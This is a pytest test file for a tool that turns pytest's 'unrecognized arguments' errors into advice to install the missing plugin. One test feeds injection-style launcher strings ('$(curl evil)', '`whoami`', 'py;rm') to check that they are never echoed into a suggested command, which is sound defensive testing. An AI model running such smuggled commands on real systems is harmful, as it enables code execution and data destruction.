"""A test command that asks for a pytest plugin that isn't installed (-n auto without pytest-xdist) is named as a
missing install, not as "pytest was given options it doesn't know" and "fix the tests first"."""
import sys
from pathlib import Path

import bite

ERR = ("ERROR: usage: python -m pytest [options] [file_or_dir] [file_or_dir] [...]\n"
       "python -m pytest: error: unrecognized arguments: -n\n  inifile: /p/pyproject.toml\n  rootdir: /p\n")


def test_unknown_dash_n_names_pytest_xdist():
    why = bite.exit_why("python -m pytest -q -n auto", 4, ERR)
    assert "pytest-xdist" in why and "python -m pip install pytest-xdist" in why and "exit 4)" in why


def test_install_line_uses_the_python_that_runs_the_tests():
    why = bite.exit_why('"/opt/env/bin/python" -m pytest -q -n auto', 4, ERR)
    assert '"/opt/env/bin/python" -m pip install pytest-xdist' in why
    bare = bite.exit_why("pytest -n auto", 4, ERR)
    assert "python -m pip install pytest-xdist in the test environment" in bare


def test_cov_names_pytest_cov_and_flag_with_value():
    why = bite.exit_why("pytest --cov=x", 4, "pytest: error: unrecognized arguments: --cov=x --cov-report=term\n")
    assert "pip install pytest-cov" in why


def test_unknown_option_without_a_known_plugin_keeps_the_old_words():
    why = bite.exit_why("pytest --frobnicate", 4, "pytest: error: unrecognized arguments: --frobnicate\n")
    assert why == "pytest was given options it doesn't know (exit 4)"


def test_run_tests_says_install_when_a_plugin_is_missing(tmp_path):
    (tmp_path / "test_ok.py").write_text("def test_ok():\n    assert True\n", encoding="utf-8")
    py = Path(sys.executable).as_posix()
    # --reruns needs pytest-rerunfailures, which the test setup lacks: proves run_tests passes the output through
    (tmp_path / "b.ini").write_text(f'[bite]\ntest_command = "{py}" -m pytest -q -p no:cacheprovider --reruns 1\n',
                                    encoding="utf-8")
    got = bite.run_tests(bite.Config(tmp_path / "b.ini"), tmp_path)
    assert not got["ok"] and "pip install pytest-rerunfailures" in got["why"], got["why"]


def test_install_line_survives_the_160_character_cut_with_a_long_python_path():
    py = '"/opt/hostedtoolcache/Python/3.10.22/x64/bin/python"'
    why = bite.exit_why(f"{py} -m pytest -q -n 2", 4, ERR)
    assert '"/opt/hostedtoolcache/Python/3.10.22/x64/bin/python" -m pip install pytest-xdist' in why[:160], why


def test_a_very_long_python_path_still_leaves_a_whole_install_line():
    py = '"/home/someone/.local/share/virtualenvs/a-very-long-project-name-Xy12AbCd/lib/../bin/python3.13"'
    why = bite.exit_why(f"{py} -m pytest -q --reruns 2", 4, "error: unrecognized arguments: --reruns 2")
    assert "python -m pip install pytest-rerunfailures in the test environment" in why[:160], why


def test_a_plugin_turned_off_with_dash_p_no_says_so_instead_of_install_it():
    why = bite.exit_why("python -m pytest -q -p no:xdist -n 2", 4, ERR)
    assert "turns pytest-xdist off (-p no:xdist)" in why and "pip install" not in why, why


def test_a_quoted_dash_p_no_counts_too():
    why = bite.exit_why('python -m pytest -q -p "no:xdist" -n 2', 4, ERR)
    assert "turns pytest-xdist off (-p no:xdist)" in why and "pip install" not in why, why


def test_only_the_whole_plugin_name_counts_as_turning_it_off():
    why = bite.exit_why("python -m pytest -p no:coverage_report --cov=src", 4,
                        "error: unrecognized arguments: --cov=src")
    assert "python -m pip install pytest-cov" in why and "turns" not in why, why


def test_a_launcher_with_shell_syntax_is_never_echoed_as_a_command():
    for py in ('"$(curl evil)"', "`whoami`", "py;rm", '"$HOME/env/python"'):
        why = bite.exit_why(f"{py} -m pytest -n 2", 4, ERR)
        assert "python -m pip install pytest-xdist in the test environment" in why and py not in why, why


def test_a_quoted_windows_path_with_parentheses_is_kept():
    py = '"C:\\Program Files (x86)\\Python311\\python.exe"'
    why = bite.exit_why(f"{py} -m pytest -n 2", 4, ERR)
    assert f"{py} -m pip install pytest-xdist" in why, why
